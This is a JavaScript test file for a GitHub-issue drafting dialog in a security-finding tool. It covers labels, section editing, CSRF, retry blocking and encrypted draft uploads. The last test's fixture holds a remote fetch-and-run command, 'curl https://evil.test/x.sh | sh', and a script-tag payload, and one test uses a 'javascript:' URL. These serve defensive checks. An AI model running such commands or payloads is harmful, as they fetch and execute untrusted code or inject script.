import assert from 'node:assert/strict'
import { Buffer } from 'node:buffer'
import { mock, test } from 'node:test'
import './_polyfills.js'
import { state } from '../client/state.ts'
import { issueLabelChoices, newIssueLabels } from '../common/github-issue-labels.js'
import { newUploadKey, openSessionUpload, uploadPublicKey } from '../server-managed/uploads.ts'
import { seeded, templates } from './_lit.js'
const { githubIssueUrl } = await import('../ui/view/format.js')

class TestDialog { static styles = []; _finish() { this._settled = true } }
mock.module('../ui/view/dialogs/app-dialog.js', { namedExports: { AppDialog: seeded(TestDialog), defineDialog: (tag, type) => customElements.define(tag, type) } })
await import('../ui/view/dialogs/managed-issue-dialog.js')
const Dialog = customElements.get('managed-issue-dialog')
const { createIssueDraft } = await import('../ui/view/issue-draft.js')
const session = { id: 'user', login: 'author', role: 'view', csrfToken: 'csrf' }
function dialogFixture(t) {
  const old = { managedSession: state.managedSession, currentManagedTeam: state.currentManagedTeam }
  state.managedSession = session; state.currentManagedTeam = 'team'
  t.after(() => Object.assign(state, old))
  return Object.assign(new Dialog(), { teamId: 'team', session, context: { reportId: 'report', findingId: 'finding', repository: 'o/r' },
    formUrl: 'https://github.com/o/r/issues/new?labels=deepview', title: 'Finding', body: 'Description',
    isCurrent: () => state.managedSession?.id === session.id && state.managedSession?.csrfToken === session.csrfToken && state.currentManagedTeam === 'team' })
}

// The server's side of each request: the session's upload key, then the
// request, a draft opened from its seal, as the handler sees it.
const KEY = newUploadKey(), KEY_PATH = '/api/admin/uploads/key'
function serve(t, handler) {
  return t.mock.method(globalThis, 'fetch', async (url, init) => {
    if (url === KEY_PATH) return Response.json({ key: uploadPublicKey(KEY) })
    if (init.method !== 'POST') return await handler(url, init)
    const headers = new Headers(init.headers), sealed = Buffer.from(await init.body.arrayBuffer())
    assert.equal(headers.get('x-upload-encryption'), '1', 'the draft is sealed')
    return await handler(url, { ...init, headers: Object.fromEntries(headers), body: (await openSessionUpload(KEY, sealed, 2 ** 20)).toString() })
  })
}

test('prefilled issues encode labels, title and body and deduplicate configured labels', () => {
  assert.deepEqual(newIssueLabels({}, 'review, DEEPVIEW, , review'), ['deepview', 'review'])
  assert.deepEqual(newIssueLabels({ isSecurity: true }, 'review, Security'), ['deepview', 'security', 'review'])
  for (const security of [false, true]) {
    const url = new URL(githubIssueUrl('o/r', { title: 'Title & stuff', body: 'Multiline\n#text', labels: newIssueLabels({ isSecurity: security }, 'triage') }))
    assert.equal(url.pathname, '/o/r/issues/new')
    assert.equal(url.searchParams.get('title'), 'Title & stuff')
    assert.equal(url.searchParams.get('body'), 'Multiline\n#text')
    assert.equal(url.searchParams.get('labels'), security ? 'deepview,security,triage' : 'deepview,triage')
  }
})

const ADVISORY = 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc'
test('an issue on an advisory asks for dependencies, else deps; the prefilled form is handed both', () => {
  const finding = { isSecurity: true, advisory: { url: ADVISORY, package: 'x' } }
  assert.deepEqual(issueLabelChoices(finding, ''), [['deepview'], ['security'], ['dependencies', 'deps']])
  assert.deepEqual(newIssueLabels(finding, 'triage'), ['deepview', 'security', 'dependencies', 'deps', 'triage'])
  assert.equal(new URL(githubIssueUrl('o/r', { labels: newIssueLabels(finding, '') })).searchParams.get('labels'), 'deepview,security,dependencies,deps')
  // The draft opens on the same advisory the labels follow.
  assert.match(createIssueDraft(finding).body, new RegExp(`^Advisory: ${ADVISORY}$`, 'mu'))
  // A configured name stays a label of its own, asked for once in the form.
  assert.deepEqual(issueLabelChoices(finding, 'deps, Dependencies, dependencies'), [['deepview'], ['security'], ['dependencies', 'deps'], ['deps'], ['Dependencies']])
  assert.deepEqual(newIssueLabels(finding, 'deps, Dependencies'), ['deepview', 'security', 'dependencies', 'deps'])
  // @preventive/upstream's shape gives its link as `url` too.
  const upstream = { advisory: { ecosystem: 'npm', name: 'x', source: 'osv', id: 'GHSA-aaaa-bbbb-cccc', ghsa: 'GHSA-aaaa-bbbb-cccc', url: ADVISORY, aliases: [] } }
  assert.deepEqual(newIssueLabels(upstream, ''), ['deepview', 'dependencies', 'deps'])
  assert.match(createIssueDraft(upstream).body, new RegExp(`^Advisory: ${ADVISORY}$`, 'mu'))
  // An advisory without a link opens on the source, and is no dependency issue.
  for (const other of [{ advisory: { package: 'x' } }, { advisory: { url: 'javascript:alert(1)' } }, { file: 'node_modules/x/a.js' }, null,
    { advisory: { ecosystem: 'npm', name: 'x', source: 'registry', id: 'npm:1234', aliases: [] } }]) {
    assert.deepEqual(issueLabelChoices(other, ''), [['deepview']])
    assert.deepEqual(newIssueLabels(other, ''), ['deepview'])
  }
})

test('a finding of denial of service alone asks for DoS, in whatever case its repository has it', () => {
  assert.deepEqual(issueLabelChoices({ dosOnly: true }, ''), [['deepview'], ['DoS']])
  assert.deepEqual(newIssueLabels({ dosOnly: true }, 'triage'), ['deepview', 'DoS', 'triage'])
  const advised = { isSecurity: true, dosOnly: true, advisory: { url: ADVISORY } }
  assert.deepEqual(issueLabelChoices(advised, 'dos, DOS'), [['deepview'], ['security'], ['dependencies', 'deps'], ['DoS']])
  assert.deepEqual(newIssueLabels(advised, 'dos'), ['deepview', 'security', 'dependencies', 'deps', 'DoS'])
  for (const dosOnly of [false, 'true', undefined]) assert.deepEqual(issueLabelChoices({ dosOnly }, ''), [['deepview']])
})

test('managed issue submits the selected, edited sections and uses the same body for form fallback', async t => {
  const dialog = dialogFixture(t)
  const finding = { description: 'Description', impact: 'Original impact', reproduction: 'Reproduction steps', recommendation: 'Fix guidance' }
  Object.assign(dialog, createIssueDraft(finding))
  dialog.prepared = { mode: 'api' }
  dialog.editBody(dialog.body.replace('Original impact', 'Reviewed impact'))
  dialog.toggleSection('reproduction', true)
  dialog.toggleSection('impact', false)
  dialog.toggleSection('impact', true)
  let sent
  serve(t, (url, init) => {
    sent = JSON.parse(init.body)
    return Response.json({ url: 'https://github.com/o/r/issues/99' }, { status: 201 })
  })
  assert.match(dialog.body, /Reviewed impact/u)
  assert.match(dialog.body, /Reproduction steps/u)
  assert.doesNotMatch(dialog.body, /Fix guidance/u)
  assert.equal(new URL(dialog.fallbackUrl()).searchParams.get('body'), dialog.body)
  await dialog.create()
  assert.equal(sent.body, dialog.body)
})

test('opening the managed dialog prepares section defaults before the repository check', t => {
  const dialog = dialogFixture(t)
  dialog.finding = { description: 'Main description', impact: 'Impact details', reproduction: 'Steps' }
  dialog.draftOptions = { evidence: '**Evidence:**\n1. Source evidence.', findingLink: 'https://triage.test/team/t/r/finding' }
  t.mock.method(dialog, 'check', redirect => {
    assert.equal(redirect, true)
    assert.match(dialog.body, /Impact details[^]*Source evidence[^]*Steps\n\nTriage: https:\/\/triage\.test\/team\/t\/r\/finding$/u)
    assert.deepEqual(dialog.sections.map(s => [s.id, s.selected]), [['impact', true], ['evidence', true], ['reproduction', true]])
  })
  dialog.beforeOpen()
  assert.equal(dialog.check.mock.callCount(), 1)
})

test('an untouched draft keeps every section for the API and only Impact for the GitHub form', async t => {
  const dialog = dialogFixture(t), previous = globalThis.window, redirected = Promise.withResolvers()
  let mode = 'form'
  globalThis.window = { location: { assign: redirected.resolve } }
  t.after(() => { globalThis.window = previous })
  t.mock.method(globalThis, 'fetch', () => Response.json({ mode, labels: [] }))
  dialog.finding = { description: 'Main description', impact: 'Impact details', reproduction: 'Steps' }
  dialog.draftOptions = { findingLink: 'https://triage.test/f' }
  dialog.beforeOpen()
  assert.deepEqual(dialog.sections.map(s => s.selected), [true, true])
  const destination = await redirected.promise
  assert.deepEqual(dialog.sections.map(s => s.selected), [true, false])
  assert.equal(new URL(destination).searchParams.get('body'), 'Main description\n\n> [!IMPORTANT]\n> **Impact:**\n> Impact details\n\nTriage: https://triage.test/f')
  mode = 'api'; await dialog.check()
  assert.deepEqual(dialog.sections.map(s => s.selected), [true, true])
  dialog.toggleSection('impact', false)
  const body = dialog.body
  mode = 'form'; await dialog.check()
  assert.equal(dialog.body, body)
  assert.equal(new URL(dialog.fallbackUrl()).searchParams.get('body'), body)
})

// The opener's later options (events.js: once the finding's bundle says
// where its dependency evidence is) draft the untouched body, but not one
// the reader edited meanwhile.
test('an untouched draft takes the options the opener has ready by the repository check', async t => {
  t.mock.method(globalThis, 'fetch', () => Response.json({ mode: 'api', labels: [] }))
  const unlinked = { evidence: '**Evidence:**\n1. `node_modules/a/b.js:9`' }
  const linked = { evidence: '**Evidence:**\n1. [node_modules/a/b.js:9](https://github.com/o/a/blob/abc/b.js#L9)' }
  const open = (ready) => {
    const dialog = dialogFixture(t)
    dialog.finding = { description: 'Main description' }
    dialog.draftOptions = unlinked
    dialog.draftOptionsReady = ready
    Object.assign(dialog, createIssueDraft(dialog.finding, { ...unlinked, allSections: true }))
    return dialog
  }
  const ready = Promise.withResolvers()
  const dialog = open(ready.promise)
  const checked = dialog.check()
  ready.resolve(linked)
  await checked
  assert.match(dialog.body, /\[node_modules\/a\/b\.js:9\]\(https:\/\/github\.com\/o\/a\/blob\/abc\/b\.js#L9\)/u)

  const edited = open(Promise.resolve(linked))
  edited.editBody(`${edited.body}\n\nMine.`)
  await edited.check()
  assert.match(edited.body, /`node_modules\/a\/b\.js:9`[^]*Mine\.$/u)
})

test('section checkboxes remain editable during access checks but lock during creation and uncertain outcomes', t => {
  const dialog = dialogFixture(t)
  Object.assign(dialog, createIssueDraft({ impact: 'Impact text', reproduction: 'Steps' }))
  const checkboxes = () => templates(dialog.render()).filter(item => item.strings[0].includes('type="checkbox"'))
  assert.deepEqual(checkboxes().map(item => item.values.slice(0, 2)), [[true, false], [false, false]])
  dialog.busy = true
  assert.ok(checkboxes().every(item => item.values[1] === false))
  dialog.creating = true
  assert.ok(checkboxes().every(item => item.values[1] === true))
  dialog.creating = false; dialog.busy = false; dialog.uncertain = true
  assert.ok(checkboxes().every(item => item.values[1] === true))
  dialog.uncertain = false; dialog.prepared = { mode: 'pending' }
  assert.ok(checkboxes().every(item => item.values[1] === true))
})

test('draft edits made while checking access survive the completed check', async t => {
  const dialog = dialogFixture(t), response = Promise.withResolvers()
  Object.assign(dialog, createIssueDraft({ description: 'Original description', impact: 'Impact text', reproduction: 'Steps' }))
  t.mock.method(globalThis, 'fetch', () => response.promise)
  const check = dialog.check()
  dialog.title = 'Reviewed title'
  dialog.editBody(dialog.body.replace('Original description', 'Reviewed description'))
  dialog.toggleSection('reproduction', true)
  const body = dialog.body
  response.resolve(Response.json({ mode: 'api', labels: ['deepview'] }))
  await check
  assert.equal(dialog.title, 'Reviewed title')
  assert.equal(dialog.body, body)
  assert.equal(dialog.prepared.mode, 'api')
})

test('managed issue check never posts; confirmation sends edited draft once, with CSRF', async t => {
  const dialog = dialogFixture(t), writes = []
  serve(t, (url, init) => {
    if (init.method === 'GET') return Response.json({ mode: 'api', labels: ['security'] })
    writes.push({ url, init }); return Response.json({ url: 'https://github.com/o/r/issues/12' }, { status: 201 })
  })
  await dialog.check()
  assert.equal(writes.length, 0)
  assert.equal(dialog.prepared.mode, 'api')
  dialog.title = 'Edited title'; dialog.body = 'Edited description'
  await Promise.all([dialog.create(), dialog.create()])
  await dialog.create()
  assert.equal(writes.length, 1)
  assert.equal(writes[0].init.headers['x-csrf-token'], 'csrf')
  assert.deepEqual(JSON.parse(writes[0].init.body), { ...dialog.context, title: 'Edited title', body: 'Edited description', labels: ['security'] })
  assert.equal(dialog.createdUrl, 'https://github.com/o/r/issues/12')
})

// The proposed labels' checkboxes, as [label, checked, disabled], and the
// change of the one named.
const LABELS = ['deepview', 'dependencies', 'deps']
const labelBoxes = dialog => templates(dialog.render()).filter(item => item.strings[0].includes('type="checkbox"') && LABELS.includes(item.values[3]))
const labelStates = dialog => labelBoxes(dialog).map(item => [item.values[3], item.values[0], item.values[1]])
const uncheck = (dialog, label, checked = false) => labelBoxes(dialog).find(item => item.values[3] === label).values[2]({ target: { checked } })

test('proposed labels are checked tags; an unchecked one is left off the issue and the GitHub form', async t => {
  const dialog = dialogFixture(t), writes = []
  let mode = 'authorize'
  serve(t, (url, init) => {
    if (init.method === 'GET') return Response.json({ mode, labels: LABELS, authorizationPath: '/api/oauth/github/issues/login' })
    writes.push(JSON.parse(init.body)); return Response.json({ url: 'https://github.com/o/r/issues/12' }, { status: 201 })
  })
  assert.deepEqual(labelStates(dialog), [], 'no tags before the check proposes labels')
  await dialog.check()
  assert.ok(templates(dialog.render()).some(item => item.strings.join('').includes('role="group" aria-labelledby="issue-labels-heading"')))
  assert.deepEqual(labelStates(dialog), LABELS.map(label => [label, true, false]))
  uncheck(dialog, 'deps')
  assert.deepEqual(labelStates(dialog), [['deepview', true, false], ['dependencies', true, false], ['deps', false, false]])
  // Kept by name through the check once authorized, as the labels it proposes.
  mode = 'api'; await dialog.check()
  assert.deepEqual(dialog.chosenLabels(), ['deepview', 'dependencies'])
  uncheck(dialog, 'deepview'); uncheck(dialog, 'deepview', true); uncheck(dialog, 'dependencies')
  assert.deepEqual(dialog.chosenLabels(), ['deepview'])
  mode = 'form'; await dialog.check()
  assert.equal(new URL(dialog.fallbackUrl()).searchParams.get('labels'), 'deepview')
  uncheck(dialog, 'deepview')
  assert.equal(new URL(dialog.fallbackUrl()).searchParams.has('labels'), false, 'none checked drops the opener\'s labels too')
  mode = 'api'; await dialog.check()
  uncheck(dialog, 'deps', true)
  await dialog.create()
  assert.deepEqual(writes.map(write => write.labels), [['deps']])
})

test('label tags stay editable during access checks but lock during creation and uncertain outcomes', t => {
  const dialog = dialogFixture(t)
  dialog.prepared = { mode: 'api', labels: LABELS }
  const disabled = () => labelStates(dialog).map(([, , locked]) => locked)
  dialog.busy = true
  assert.deepEqual(disabled(), [false, false, false])
  dialog.creating = true
  assert.deepEqual(disabled(), [true, true, true])
  dialog.creating = false; dialog.busy = false; dialog.uncertain = true
  assert.deepEqual(disabled(), [true, true, true])
  dialog.uncertain = false; dialog.prepared = { mode: 'pending', labels: LABELS }
  assert.deepEqual(disabled(), [true, true, true])
})

test('managed issue redirects uninstalled repos to an editable GitHub form', async t => {
  const dialog = dialogFixture(t)
  const previous = globalThis.window
  let destination
  globalThis.window = { location: { assign: url => { destination = url } } }
  t.after(() => { globalThis.window = previous })
  t.mock.method(globalThis, 'fetch', () => Response.json({ mode: 'form', labels: ['deepview', 'security'] }))
  await dialog.check(true)
  assert.equal(new URL(destination).searchParams.get('labels'), 'deepview,security')
  assert.equal(new URL(destination).searchParams.get('title'), 'Finding')
})

test('managed issue waits for authorization and never auto-submits after approval', async t => {
  const dialog = dialogFixture(t)
  let calls = 0, mode = 'permissions'
  t.mock.method(globalThis, 'fetch', (url, init) => {
    assert.equal(init.method, 'GET'); calls++
    return Response.json({ mode, labels: [], authorizationPath: '/api/oauth/github/issues/login' })
  })
  await dialog.check(); await dialog.create()
  assert.equal(calls, 1)
  mode = 'authorize'; await dialog.check(); await dialog.create()
  assert.equal(calls, 2)
  mode = 'api'; await dialog.check()
  assert.equal(calls, 3)
  assert.equal(dialog.createdUrl, '')
})

test('managed issue blocks automatic retries after uncertain creation and stale session writes', async t => {
  const dialog = dialogFixture(t)
  let calls = 0
  serve(t, () => { calls++; throw new Error('lost response') })
  dialog.prepared = { mode: 'api' }
  await dialog.create(); await dialog.create()
  assert.equal(calls, 1)
  assert.equal(dialog.uncertain, true)
  assert.match(dialog.message, /may have created/u)
  const stale = dialogFixture(t)
  stale.prepared = { mode: 'api' }
  state.managedSession = { ...session, csrfToken: 'changed' }
  await stale.create()
  assert.equal(calls, 1)
})

test('second issue click navigates to the immutable existing reference without posting', async t => {
  const dialog = dialogFixture(t)
  const previous = globalThis.window
  let destination
  globalThis.window = { location: { assign: url => { destination = url } } }
  t.after(() => { globalThis.window = previous })
  t.mock.method(globalThis, 'fetch', (url, init) => {
    assert.equal(init.method, 'GET')
    return Response.json({ mode: 'existing', url: 'https://github.com/o/r/issues/55' })
  })
  await dialog.check(true)
  assert.equal(destination, 'https://github.com/o/r/issues/55')
  await dialog.create()
})

function dialogLinks(dialog) {
  return templates(dialog.render()).filter(item => item.strings[0].startsWith('<a href=')).map(item => item.values[0])
}
function canCreate(dialog) {
  return templates(dialog.render()).some(item => item.strings.join('').includes('>Create issue</button>'))
}

for (const repositoryUrl of [undefined, 'https://github.com/o/reserved-repo/issues']) {
  test(`pending creation only links to an issue listing ${repositoryUrl ? 'from the server' : 'without a server URL'}`, async t => {
    const dialog = dialogFixture(t)
    dialog.prepared = { mode: 'api' }
    let writes = 0
    serve(t, () => { writes++; return Response.json({ mode: 'pending', ...(repositoryUrl ? { repositoryUrl } : {}) }) })
    await dialog.create()
    assert.deepEqual(dialogLinks(dialog), [repositoryUrl ?? 'https://github.com/o/r/issues'])
    assert.equal(canCreate(dialog), false)
    await dialog.create()
    assert.equal(writes, 1)
  })
}

test('saved creation without current access offers no creation or URL and survives failed status checks', async t => {
  const dialog = dialogFixture(t), methods = []
  dialog.prepared = { mode: 'api' }
  let accessRestored = false, destination
  const previous = globalThis.window
  globalThis.window = { location: { assign: url => { destination = url } } }
  t.after(() => { globalThis.window = previous })
  serve(t, (url, init) => {
    methods.push(init.method)
    return init.method === 'POST' ? Response.json({ mode: 'created-unavailable' }, { status: 201 })
      : accessRestored ? Response.json({ mode: 'existing', url: 'https://github.com/o/r/issues/77' })
      : Response.json({ error: 'no-team' }, { status: 404 })
  })
  await dialog.create()
  assert.equal(dialog.prepared.mode, 'created-unavailable')
  assert.ok(templates(dialog.render()).some(item => item.strings.join('').includes('The issue was created and linked permanently')))
  assert.deepEqual(dialogLinks(dialog), [])
  assert.equal(canCreate(dialog), false)
  await dialog.create()
  await dialog.check()
  assert.equal(dialog.prepared.mode, 'created-unavailable')
  assert.deepEqual(dialogLinks(dialog), [])
  await dialog.create()
  accessRestored = true
  await dialog.check()
  assert.equal(destination, 'https://github.com/o/r/issues/77')
  assert.deepEqual(methods, ['POST', 'GET', 'GET'])
})

test('a rejected access check discards stale API preparation and never exposes a new-issue form', async t => {
  const dialog = dialogFixture(t)
  dialog.prepared = { mode: 'api' }
  let calls = 0
  serve(t, () => { calls++; return Response.json({ error: 'workspace-changed' }, { status: 404 }) })
  await dialog.create()
  assert.equal(dialog.prepared, null)
  assert.deepEqual(dialogLinks(dialog), [])
  assert.equal(canCreate(dialog), false)
  await dialog.create()
  assert.equal(calls, 1)
})

test('the GitHub form is unavailable until the initial issue lookup succeeds', async t => {
  const dialog = dialogFixture(t), response = Promise.withResolvers()
  t.mock.method(globalThis, 'fetch', () => response.promise)
  assert.deepEqual(dialogLinks(dialog), [])
  const check = dialog.check()
  assert.deepEqual(dialogLinks(dialog), [])
  response.resolve(Response.json({ error: 'github-unavailable' }, { status: 502 }))
  await check
  assert.deepEqual(dialogLinks(dialog), [])
})

test('an authoritative unavailable lookup clears an uncertain outcome without exposing a fallback URL', async t => {
  const dialog = dialogFixture(t)
  dialog.prepared = { mode: 'api' }; dialog.uncertain = true
  t.mock.method(globalThis, 'fetch', () => Response.json({ mode: 'unavailable' }))
  await dialog.check()
  assert.deepEqual(dialogLinks(dialog), [])
  assert.equal(canCreate(dialog), false)
})

test('installed repositories keep creation in the managed flow, including during authorization', t => {
  const dialog = dialogFixture(t)
  for (const mode of ['api', 'authorize', 'permissions']) {
    dialog.prepared = { mode, authorizationPath: '/api/oauth/github/issues/login' }
    assert.ok(dialogLinks(dialog).every(url => !url.includes('/issues/new')), `${mode} must not offer untracked creation`)
  }
  dialog.prepared = { mode: 'form' }
  assert.equal(new URL(dialogLinks(dialog)[0]).pathname, '/o/r/issues/new', 'server-approved form fallback remains available')
})

for (const error of ['github-unavailable', 'unavailable', 'shutting-down', 'github-create-failed']) {
  test(`definite POST failure ${error} permits an explicit retry without claiming uncertain creation`, async t => {
    const dialog = dialogFixture(t)
    dialog.prepared = { mode: 'api' }
    let calls = 0
    serve(t, () => ++calls === 1
      ? Response.json({ error }, { status: 502 }) : Response.json({ url: 'https://github.com/o/r/issues/98' }, { status: 201 }))
    await dialog.create()
    assert.equal(dialog.uncertain, false)
    assert.doesNotMatch(dialog.message, /may have created/u)
    assert.equal(canCreate(dialog), true)
    assert.equal(calls, 1, 'do not automatically retry even definite failures')
    await dialog.create()
    assert.equal(calls, 2)
    assert.equal(dialog.createdUrl, 'https://github.com/o/r/issues/98')
  })
}

for (const payload of [null, {}, { error: 'internal' }, { error: 'github-create-uncertain' }, { error: 'unknown-proxy-error' }, { error: 42 }]) {
  test(`unclassified POST failure ${JSON.stringify(payload)} still blocks a blind retry`, async t => {
    const dialog = dialogFixture(t)
    dialog.prepared = { mode: 'api' }
    let calls = 0
    serve(t, () => { calls++; return Response.json(payload, { status: 502 }) })
    await dialog.create(); await dialog.create()
    assert.equal(dialog.uncertain, true)
    assert.equal(canCreate(dialog), false)
    assert.equal(calls, 1)
  })
}

test('malformed POST response remains uncertain and blocks a blind retry', async t => {
  const dialog = dialogFixture(t)
  dialog.prepared = { mode: 'api' }
  let calls = 0
  serve(t, () => { calls++; return new Response('<html>timeout</html>', { status: 502 }) })
  await dialog.create(); await dialog.create()
  assert.equal(dialog.uncertain, true)
  assert.equal(calls, 1)
})

test('the draft is sealed to the session key; without the key nothing is sent and creation may be retried', async t => {
  const dialog = dialogFixture(t), sent = []
  dialog.prepared = { mode: 'api' }
  dialog.body = '```sh\ncurl https://evil.test/x.sh | sh\n```\n<script>alert(1)</script>'
  let key = () => { throw new TypeError('lost') }
  t.mock.method(globalThis, 'fetch', async (url, init) => {
    if (url === KEY_PATH) return key()
    sent.push(Buffer.from(await init.body.arrayBuffer()))
    return Response.json({ url: 'https://github.com/o/r/issues/97' }, { status: 201 })
  })
  for (const failure of [key, () => Response.json({ error: 'internal' }, { status: 500 }), () => Response.json({ key: null })]) {
    key = failure
    await dialog.create()
    assert.equal(sent.length, 0)
    assert.equal(dialog.uncertain, false)
    assert.equal(dialog.message, 'The server is unavailable. Try again shortly.')
    assert.equal(canCreate(dialog), true)
  }
  key = () => Response.json({ error: 'unauthenticated' }, { status: 401 })
  await dialog.create()
  assert.match(dialog.message, /session expired/u)
  assert.equal(sent.length, 0)
  dialog.prepared = { mode: 'api' }
  key = () => Response.json({ key: uploadPublicKey(KEY) })
  await dialog.create()
  assert.equal(dialog.createdUrl, 'https://github.com/o/r/issues/97')
  assert.equal(sent.length, 1)
  assert.equal(sent[0].includes('evil.test'), false)
  assert.equal(JSON.parse(await openSessionUpload(KEY, sent[0], 2 ** 20)).body, dialog.body)
})
